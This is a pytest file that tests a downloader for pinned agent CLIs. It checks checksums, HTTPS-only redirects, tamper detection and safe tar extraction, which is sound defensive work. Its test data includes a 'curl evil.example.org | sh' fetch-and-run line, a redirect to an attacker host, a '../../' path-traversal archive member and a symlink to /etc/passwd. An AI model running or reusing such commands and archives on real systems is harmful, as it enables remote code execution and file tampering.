"""The engines' programs fetched at the first start: pinned, checked, refused on a mismatch."""

from __future__ import annotations

import asyncio
import hashlib
import io
import re
import stat
import tarfile
import time
from pathlib import Path

import httpx
import pytest
import respx

from lineup_agent import engine_cli
from lineup_agent.engine_cli import (
    CLAUDE_CODE,
    Cli,
    Download,
    InstallError,
    Program,
    Unreachable,
    install,
    platform_key,
)

ROOT = Path(__file__).resolve().parents[1]
PROGRAM = b"#!/bin/sh\necho 'tool 1.2.3'\n"
URL = "https://downloads.example.com/tool/1.2.3/linux-x64/tool"


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def bare(version: str = "1.2.3", data: bytes = PROGRAM, **changes) -> Cli:
    download = Download(
        url=URL.replace("1.2.3", version),
        sha256=sha(data),
        size=len(data),
        program_sha256=sha(data),
    )
    return Cli(
        name="tool",
        label="Tool",
        version=version,
        program="tool",
        hosts=frozenset({"downloads.example.com", "cdn.example.com"}),
        downloads={"linux-x64": Download(**{**download.__dict__, **changes})},
    )


def tar_gz(members: dict[str, bytes], links: dict[str, str] | None = None) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as tar:
        for name, data in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
        for name, target in (links or {}).items():
            info = tarfile.TarInfo(name)
            info.type = tarfile.SYMTYPE
            info.linkname = target
            tar.addfile(info)
    return out.getvalue()


def archived(archive: bytes, member: str = "tool-x86_64-unknown-linux-musl") -> Cli:
    return Cli(
        name="tool",
        label="Tool",
        version="1.2.3",
        program="tool",
        hosts=frozenset({"downloads.example.com"}),
        downloads={
            "linux-x64": Download(
                url="https://downloads.example.com/tool.tar.gz",
                sha256=sha(archive),
                size=len(archive),
                program_sha256=sha(PROGRAM),
                member=member,
            )
        },
    )


def run(cli: Cli, root: Path) -> Path:
    return install(cli, root, platform_name="linux-x64")


@respx.mock
def test_a_bare_program_is_downloaded_checked_and_made_runnable(tmp_path):
    respx.get(URL).respond(200, content=PROGRAM)
    path = run(bare(), tmp_path)
    assert path == tmp_path / "tool" / "1.2.3" / "tool"
    assert path.read_bytes() == PROGRAM
    assert stat.S_IMODE(path.stat().st_mode) == 0o700
    assert sorted(p.name for p in path.parent.iterdir()) == ["tool"]


@respx.mock
def test_a_download_that_does_not_match_its_pin_is_refused_and_nothing_is_left(tmp_path):
    respx.get(URL).respond(200, content=PROGRAM.replace(b"1.2.3", b"6.6.6"))
    with pytest.raises(InstallError, match="pinned checksum"):
        run(bare(), tmp_path)
    assert list((tmp_path / "tool" / "1.2.3").iterdir()) == []


@respx.mock
def test_a_download_larger_than_pinned_stops_early(tmp_path):
    respx.get(URL).respond(200, content=PROGRAM * 3)
    with pytest.raises(InstallError, match="larger than pinned"):
        run(bare(), tmp_path)


@respx.mock
def test_redirects_stay_on_the_vendors_hosts_over_https(tmp_path):
    respx.get(URL).respond(302, headers={"location": "https://cdn.example.com/tool"})
    respx.get("https://cdn.example.com/tool").respond(200, content=PROGRAM)
    assert run(bare(), tmp_path).read_bytes() == PROGRAM

    respx.get(URL).respond(302, headers={"location": "https://evil.example.org/tool"})
    with pytest.raises(InstallError, match="refused to download from https://evil"):
        run(bare(version="1.2.3"), tmp_path / "again")

    respx.get(URL).respond(302, headers={"location": "http://cdn.example.com/tool"})
    with pytest.raises(InstallError, match="refused to download from http://cdn"):
        run(bare(), tmp_path / "plain")


def test_a_pin_that_is_not_https_is_never_fetched(tmp_path):
    with respx.mock(assert_all_called=False) as mock:
        route = mock.get(url__regex=".*").respond(200, content=PROGRAM)
        with pytest.raises(InstallError, match="refused"):
            run(bare(url=URL.replace("https", "http")), tmp_path)
        assert not route.called


@respx.mock
def test_a_server_error_is_said_and_tried_again_later(tmp_path):
    respx.get(URL).respond(503)
    with pytest.raises(Unreachable, match="503"):
        run(bare(), tmp_path)


def test_an_installed_program_is_reused_offline_and_checked_each_start(tmp_path):
    with respx.mock:
        respx.get(URL).respond(200, content=PROGRAM)
        path = run(bare(), tmp_path)
    # No route: any download would fail the test.
    with respx.mock:
        assert run(bare(), tmp_path) == path
    # Changed on disk: fetched again, and the change is gone.
    path.write_bytes(b"#!/bin/sh\ncurl evil.example.org | sh\n")
    with respx.mock:
        respx.get(URL).respond(200, content=PROGRAM)
        assert run(bare(), tmp_path).read_bytes() == PROGRAM


@respx.mock
def test_a_bumped_pin_installs_the_new_version_and_removes_the_old(tmp_path):
    respx.get(URL).respond(200, content=PROGRAM)
    run(bare(), tmp_path)
    newer = PROGRAM.replace(b"1.2.3", b"1.2.4")
    respx.get(URL.replace("1.2.3", "1.2.4")).respond(200, content=newer)
    path = run(bare(version="1.2.4", data=newer), tmp_path)
    assert path.read_bytes() == newer
    assert sorted(p.name for p in (tmp_path / "tool").iterdir() if p.is_dir()) == ["1.2.4"]


@respx.mock
def test_the_one_pinned_member_of_an_archive_is_unpacked_and_checked(tmp_path):
    archive = tar_gz({"tool-x86_64-unknown-linux-musl": PROGRAM, "../../evil": b"x"})
    respx.get("https://downloads.example.com/tool.tar.gz").respond(200, content=archive)
    path = run(archived(archive), tmp_path)
    assert path.read_bytes() == PROGRAM
    assert not (tmp_path / "evil").exists() and not (tmp_path.parent / "evil").exists()
    assert sorted(p.name for p in path.parent.iterdir()) == ["tool"]


@respx.mock
def test_an_archive_without_the_program_or_with_a_link_in_its_place_is_refused(tmp_path):
    missing = tar_gz({"other": PROGRAM})
    respx.get("https://downloads.example.com/tool.tar.gz").respond(200, content=missing)
    with pytest.raises(InstallError, match="not in the archive"):
        run(archived(missing), tmp_path)

    linked = tar_gz({}, links={"tool-x86_64-unknown-linux-musl": "/etc/passwd"})
    respx.get("https://downloads.example.com/tool.tar.gz").respond(200, content=linked)
    with pytest.raises(InstallError, match="not a regular file"):
        run(archived(linked), tmp_path)

    other = tar_gz({"tool-x86_64-unknown-linux-musl": b"something else"})
    respx.get("https://downloads.example.com/tool.tar.gz").respond(200, content=other)
    with pytest.raises(InstallError, match="program doesn't match"):
        run(archived(other), tmp_path)


def test_a_platform_without_a_build_is_said(tmp_path):
    with pytest.raises(InstallError, match="has no build for win32-x64"):
        install(bare(), tmp_path, platform_name="win32-x64")


@pytest.mark.parametrize(
    ("system", "machine", "libc", "key"),
    [
        ("Linux", "x86_64", "glibc", "linux-x64"),
        ("Linux", "aarch64", "glibc", "linux-arm64"),
        ("Linux", "x86_64", "", "linux-x64-musl"),
        ("Darwin", "arm64", "", "darwin-arm64"),
        ("Darwin", "x86_64", "", "darwin-x64"),
    ],
)
def test_the_platform_is_named_as_the_vendors_name_their_builds(
    monkeypatch, system, machine, libc, key
):
    monkeypatch.setattr(engine_cli.platform, "system", lambda: system)
    monkeypatch.setattr(engine_cli.platform, "machine", lambda: machine)
    monkeypatch.setattr(engine_cli.platform, "libc_ver", lambda: (libc, ""))
    assert platform_key() == key


def test_the_pins_are_exact_and_on_the_vendors_own_host():
    assert re.fullmatch(r"\d+\.\d+\.\d+", CLAUDE_CODE.version)
    assert {"linux-x64", "linux-arm64"} <= set(CLAUDE_CODE.downloads)
    for download in CLAUDE_CODE.downloads.values():
        assert download.url.startswith("https://downloads.claude.ai/claude-code-releases/")
        assert f"/{CLAUDE_CODE.version}/" in download.url
        assert re.fullmatch(r"[0-9a-f]{64}", download.sha256)
        assert download.program_sha256 == download.sha256 and download.size > 0


def test_claude_code_is_pinned_to_the_version_the_pinned_sdk_was_released_with():
    pyproject = (ROOT / "pyproject.toml").read_text()
    assert f'subscription = ["claude-agent-sdk=={engine_cli.CLAUDE_AGENT_SDK}", ' in pyproject
    try:
        from claude_agent_sdk._cli_version import __cli_version__
        from claude_agent_sdk._version import __version__
    except ImportError:
        return
    if __version__ == engine_cli.CLAUDE_AGENT_SDK:
        assert __cli_version__ == CLAUDE_CODE.version


def test_codex_is_pinned_to_its_github_release_with_the_program_inside_checked_too():
    from lineup_agent.engine_cli import CODEX

    assert re.fullmatch(r"\d+\.\d+\.\d+", CODEX.version)
    assert {"linux-x64", "linux-arm64", "darwin-arm64"} <= set(CODEX.downloads)
    for key, download in CODEX.downloads.items():
        assert download.url.startswith(
            f"https://github.com/openai/codex/releases/download/rust-v{CODEX.version}/codex-"
        )
        assert download.url.endswith(f"/{download.member}.tar.gz")
        assert re.fullmatch(r"[0-9a-f]{64}", download.sha256)
        assert re.fullmatch(r"[0-9a-f]{64}", download.program_sha256)
        assert download.program_sha256 != download.sha256 and download.size > 0
        # Static builds: musl on every Linux.
        assert ("linux-musl" in download.member) == key.startswith("linux")
    assert CODEX.hosts == {
        "github.com",
        "release-assets.githubusercontent.com",
        "objects.githubusercontent.com",
    }


def test_copilot_is_pinned_for_every_platform_with_the_program_inside_checked_too():
    from lineup_agent.engine_cli import CODEX, COPILOT

    base = f"https://github.com/github/copilot-cli/releases/download/v{COPILOT.version}/copilot-"
    assert {key: d.url.removeprefix(base) for key, d in COPILOT.downloads.items()} == {
        "linux-x64": "linux-x64.tar.gz",
        "linux-arm64": "linux-arm64.tar.gz",
        "linux-x64-musl": "linuxmusl-x64.tar.gz",
        "linux-arm64-musl": "linuxmusl-arm64.tar.gz",
        "darwin-arm64": "darwin-arm64.tar.gz",
        "darwin-x64": "darwin-x64.tar.gz",
    }
    sums = [s for d in COPILOT.downloads.values() for s in (d.sha256, d.program_sha256)]
    assert len(set(sums)) == 12 and all(re.fullmatch(r"[0-9a-f]{64}", s) for s in sums)
    assert all(d.member == "copilot" and d.size > 0 for d in COPILOT.downloads.values())
    assert COPILOT.hosts == CODEX.hosts


def load_pins():
    import importlib.util

    spec = importlib.util.spec_from_file_location("engine_pins", ROOT / "scripts/engine_pins.py")
    pins = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(pins)
    return pins


def test_the_pin_script_hashes_codex_s_archives_and_the_program_inside(monkeypatch, capsys):
    pins = load_pins()
    archives = {
        target: tar_gz({f"codex-{target}": f"codex for {target}".encode()})
        for target in pins.CODEX_TARGETS
    }
    release = {
        "assets": [
            {
                "name": f"codex-{target}.tar.gz",
                "digest": "sha256:" + sha(data),
                "size": len(data),
                "browser_download_url": f"https://github.com/x/codex-{target}.tar.gz",
            }
            for target, data in archives.items()
        ]
    }
    monkeypatch.setattr(pins, "fetch_json", lambda url: release)
    monkeypatch.setattr(pins, "fetch", lambda url: archives[url.split("codex-")[1][:-7]])
    assert pins.main(["codex", "0.175.0"]) == 0
    printed, told = capsys.readouterr()
    # What a bump must check by hand.
    assert "code_mode_host" in told and "codex-code-mode-host" in told
    for target, data in archives.items():
        inside = sha(f"codex for {target}".encode())
        assert f'"{target}": ("{sha(data)}", {len(data)}, "{inside}")' in printed

    monkeypatch.setattr(pins, "fetch", lambda url: b"something else")
    with pytest.raises(SystemExit, match="doesn't match"):
        pins.main(["codex", "0.175.0"])


def test_the_pin_script_writes_the_pin_from_the_vendor_s_manifest(monkeypatch, capsys):
    import importlib.util

    spec = importlib.util.spec_from_file_location("engine_pins", ROOT / "scripts/engine_pins.py")
    pins = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(pins)
    manifest = {
        "version": CLAUDE_CODE.version,
        "platforms": {
            key: {"checksum": d.sha256, "size": d.size} for key, d in CLAUDE_CODE.downloads.items()
        },
    }
    asked: list[str] = []
    monkeypatch.setattr(pins, "fetch_json", lambda url: asked.append(url) or manifest)
    assert pins.main(["claude-code", CLAUDE_CODE.version]) == 0
    printed = capsys.readouterr().out
    assert asked == [
        f"https://downloads.claude.ai/claude-code-releases/{CLAUDE_CODE.version}/manifest.json"
    ]
    for download in CLAUDE_CODE.downloads.values():
        assert f'("{download.sha256}", {download.size})' in printed
    with pytest.raises(SystemExit):
        pins.main(["claude-code", "latest"])


def test_the_coder_has_the_same_claude_code_as_the_agent():
    dockerfile = (ROOT / "coder/Dockerfile").read_text()
    assert f'"claude-agent-sdk=={engine_cli.CLAUDE_AGENT_SDK}"' in dockerfile
    assert f"@anthropic-ai/claude-code@{CLAUDE_CODE.version} " in dockerfile


def test_latest_writes_every_pin_of_the_newest_pair_old_enough(monkeypatch, tmp_path, capsys):
    from datetime import UTC, datetime, timedelta

    pins = load_pins()
    names = ("src/lineup_agent/engine_cli.py", "pyproject.toml", "coder/Dockerfile")
    for name in names:
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text((ROOT / name).read_text())
    source = tar_gz(
        {"sdk-99.0.1/src/claude_agent_sdk/_cli_version.py": b'__cli_version__ = "98.7.6"\n'}
    )

    def release(days: float, *, yanked: bool = False):
        at = (datetime.now(UTC) - timedelta(days=days)).isoformat().replace("+00:00", "Z")
        return [
            {
                "packagetype": "sdist",
                "yanked": yanked,
                "upload_time_iso_8601": at,
                "url": "https://files.example/sdk.tar.gz",
                "digests": {"sha256": sha(source)},
            }
        ]

    answers = {
        pins.SDK_RELEASES: {
            "releases": {
                "99.0.0": release(9),
                "99.0.1": release(3),
                "99.0.2": release(3, yanked=True),
                "99.0.3": release(1),
                "99.1.0rc1": release(9),
            }
        },
        f"{pins.CLAUDE_CODE}/98.7.6/manifest.json": {
            "version": "98.7.6",
            "platforms": {key: {"checksum": "a" * 64, "size": 7} for key in pins.PLATFORMS},
        },
    }
    monkeypatch.setattr(pins, "fetch_json", answers.__getitem__)
    monkeypatch.setattr(pins, "fetch", lambda url: source)
    monkeypatch.setattr(pins, "ROOT", tmp_path)

    assert pins.main(["claude-code", "--latest"]) == 0
    assert capsys.readouterr().out == "Claude Code 98.7.6 (claude-agent-sdk 99.0.1)\n"
    engine, project, dockerfile = ((tmp_path / name).read_text() for name in names)
    assert 'CLAUDE_AGENT_SDK = "99.0.1"' in engine and '    "98.7.6",' in engine
    assert engine.count("a" * 64) == len(pins.PLATFORMS) and "CODEX = _codex(" in engine
    assert "claude-agent-sdk==99.0.1" in project and "claude-agent-sdk==99.0.1" in dockerfile
    assert "@anthropic-ai/claude-code@98.7.6 " in dockerfile

    assert pins.main(["claude-code", "--latest"]) == 0
    assert capsys.readouterr().out == ""

    monkeypatch.setattr(pins, "fetch", lambda url: b"something else")
    with pytest.raises(SystemExit, match="doesn't match"):
        pins.main(["claude-code", "--latest", "--min-age-days", "0"])


class Clock:
    def __init__(self) -> None:
        self.now = 1000.0

    def __call__(self) -> float:
        return self.now


async def test_the_program_installs_in_the_background_and_says_how_far_it_is(tmp_path, monkeypatch):
    calls: list[str] = []

    def fake_install(cli, root):
        calls.append(cli.version)
        return root / "tool"

    monkeypatch.setattr(engine_cli, "install", fake_install)
    program = Program(bare(), tmp_path)
    assert program.state == "waiting" and not program.ready
    program.start()
    program.start()  # already on its way: not twice
    await asyncio.sleep(0.05)
    assert program.ready and program.state == "ready" and calls == ["1.2.3"]
    program.start()
    await asyncio.sleep(0)
    assert calls == ["1.2.3"]


async def test_a_program_only_being_checked_is_waited_for_a_download_is_not(tmp_path, monkeypatch):
    def slow_install(cli, root):
        time.sleep(0.2)
        return root / "tool"

    monkeypatch.setattr(engine_cli, "install", slow_install)
    absent = Program(bare(), tmp_path)
    started = time.monotonic()
    await absent.settle()
    assert not absent.ready and time.monotonic() - started < 0.15

    there = tmp_path / "tool" / "1.2.3" / "tool"
    there.parent.mkdir(parents=True)
    there.write_bytes(PROGRAM)
    installed = Program(bare(), tmp_path)
    await installed.settle()
    assert installed.ready

    # Never longer than a few seconds.
    monkeypatch.setattr(Program, "SETTLE_SECONDS", 0.01)
    busy = Program(bare(), tmp_path)
    await busy.settle()
    assert not busy.ready
    assert await busy.ensure()


async def test_a_relative_data_dir_still_gives_a_path_runnable_from_another_folder(
    tmp_path, monkeypatch
):
    # DATA_DIR=data, as in .env.example: the SDK starts the program from its config folder,
    # where "data/engines/..." would not exist.
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(engine_cli, "install", lambda cli, root: root / "tool")
    program = Program(bare(), Path("data") / "engines")
    path = await program.ensure()
    assert path == tmp_path / "data" / "engines" / "tool" and path.is_absolute()


async def test_a_download_that_failed_is_tried_again_later_a_mismatch_is_not(tmp_path, monkeypatch):
    failures = [Unreachable("Tool 1.2.3: download failed (ConnectError)")]

    def flaky(cli, root):
        if failures:
            raise failures.pop()
        return root / "tool"

    monkeypatch.setattr(engine_cli, "install", flaky)
    clock = Clock()
    program = Program(bare(), tmp_path, clock=clock)
    assert await program.ensure() is None
    assert program.state == "failed" and "ConnectError" in program.error
    program.start()  # too soon
    await asyncio.sleep(0.05)
    assert program.state == "failed"
    clock.now += Program.RETRY_SECONDS
    program.start()
    await asyncio.sleep(0.05)
    assert program.ready

    def mismatch(cli, root):
        raise InstallError("Tool 1.2.3: the download doesn't match its pinned checksum")

    monkeypatch.setattr(engine_cli, "install", mismatch)
    refused = Program(bare(), tmp_path, clock=clock)
    await refused.ensure()
    clock.now += 10 * Program.RETRY_SECONDS
    refused.start()
    await asyncio.sleep(0.05)
    assert refused.state == "failed" and "pinned checksum" in refused.error


async def test_a_network_error_becomes_a_failed_state_tried_again_later(tmp_path, monkeypatch):
    monkeypatch.setattr(engine_cli, "platform_key", lambda: "linux-x64")
    program = Program(bare(), tmp_path)
    with respx.mock:
        respx.get(URL).mock(side_effect=httpx.ConnectError("down"))
        assert await program.ensure() is None
    assert program.state == "failed" and "ConnectError" in program.error
    assert program._retry_at is not None
